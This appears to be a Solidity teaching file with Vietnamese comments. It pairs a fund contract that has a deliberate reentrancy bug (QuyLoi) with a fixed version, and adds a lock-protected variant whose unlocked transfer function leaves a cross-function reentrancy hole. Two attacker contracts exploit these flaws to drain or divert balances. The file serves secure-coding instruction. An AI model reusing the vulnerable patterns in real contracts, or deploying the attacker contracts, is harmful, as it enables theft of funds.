// SPDX-License-Identifier: MIT
pragma solidity ^0.9.0;

// Hợp đồng có tên kết thúc bằng Loi cố ý chứa lỗi để học.

/// LỖI: gửi tiền trước khi xóa số dư.
contract QuyLoi {
    mapping(address => uint256) public soDu;

    function gui() external payable { soDu[msg.sender] += msg.value; }

    function rut() external {
        uint256 v = soDu[msg.sender];
        (bool ok, ) = msg.sender.call{value: v}("");
        require(ok, "gui that bai");
        soDu[msg.sender] = 0;
    }
}

/// Sửa: kiểm tra, cập nhật, sau đó mới gọi ra ngoài.
contract QuyDung {
    mapping(address => uint256) public soDu;

    function gui() external payable { soDu[msg.sender] += msg.value; }

    function rut() external {
        uint256 v = soDu[msg.sender];
        soDu[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: v}("");
        require(ok, "gui that bai");
    }
}

/// LỖI: có khóa ở rut nhưng hàm chuyen không dùng khóa.
contract QuyKhoaLoi {
    mapping(address => uint256) public soDu;
    bool transient dangChay;

    error TaiNhap();

    modifier khoa() {
        if (dangChay) revert TaiNhap();
        dangChay = true;
        _;
        dangChay = false;
    }

    function gui() external payable { soDu[msg.sender] += msg.value; }

    function chuyen(address den, uint256 v) external {
        soDu[msg.sender] -= v;
        soDu[den] += v;
    }

    function rut() external khoa {
        uint256 v = soDu[msg.sender];
        (bool ok, ) = msg.sender.call{value: v}("");
        require(ok, "gui that bai");
        soDu[msg.sender] = 0;
    }
}

interface IQuy {
    function gui() external payable;
    function rut() external;
    function chuyen(address den, uint256 v) external;
    function soDu(address x) external view returns (uint256);
}

/// Bên tấn công: gọi lại rut mỗi khi nhận tiền.
contract TanCong {
    IQuy immutable quy;
    uint256 conLai;

    constructor(IQuy q) { quy = q; }

    function batDau(uint256 lan) external payable {
        conLai = lan;
        quy.gui{value: msg.value}();
        quy.rut();
    }

    receive() external payable {
        if (conLai > 0) {
            conLai--;
            quy.rut();
        }
    }
}

/// Tấn công qua hàm khác: chuyển số dư cho đồng phạm khi đang nhận tiền.
contract TanCongCheo {
    IQuy immutable quy;
    address immutable dongPham;

    constructor(IQuy q, address d) { quy = q; dongPham = d; }

    function batDau() external payable {
        quy.gui{value: msg.value}();
        quy.rut();
    }

    receive() external payable {
        quy.chuyen(dongPham, quy.soDu(address(this)));
    }
}
